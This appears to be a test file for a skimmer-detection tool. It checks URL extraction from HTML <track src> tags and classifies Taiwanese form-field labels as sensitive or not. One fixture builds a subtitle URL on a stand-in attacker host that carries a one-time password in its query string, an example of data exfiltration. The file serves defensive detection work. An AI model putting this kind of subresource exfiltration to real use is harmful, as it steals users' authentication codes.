import { describe, expect, it } from 'vitest';
import { extractSubresourceUrlsFromHtml, isSensitiveFieldMetadata } from '../src/detection/skimmer';

describe('Wave 12 (v1.9.2) — <track src> subresource & Taiwan utility/medical field precision', () => {
  it('extracts cross-site WebVTT subtitle URLs from <track src="..."> markup', () => {
    const html = '<video><track default kind="subtitles" src="https://evil.example/sub.vtt?otp=884920"></video>';
    expect(extractSubresourceUrlsFromHtml(html)).toContain('https://evil.example/sub.vtt?otp=884920');
  });

  it('treats 動態密碼 / 健保卡號 / 金融卡號 as sensitive while sparing 台電電號 / 門診科別代碼 / 訂位代號', () => {
    const base = { type: 'text', autocomplete: '', id: '', ariaLabel: '' };
    expect(isSensitiveFieldMetadata({ ...base, name: 'otp', placeholder: '動態密碼' })).toBe(true);
    expect(isSensitiveFieldMetadata({ ...base, name: 'nhi', placeholder: '健保卡號' })).toBe(true);
    expect(isSensitiveFieldMetadata({ ...base, name: 'debit', placeholder: '金融卡號' })).toBe(true);

    expect(isSensitiveFieldMetadata({ ...base, name: 'power_meter_no', placeholder: '台電電號' })).toBe(false);
    expect(isSensitiveFieldMetadata({ ...base, name: 'dept_code', placeholder: '門診科別代碼' })).toBe(false);
    expect(isSensitiveFieldMetadata({ ...base, name: 'thsr_pnr', placeholder: '訂位代號' })).toBe(false);
  });
});
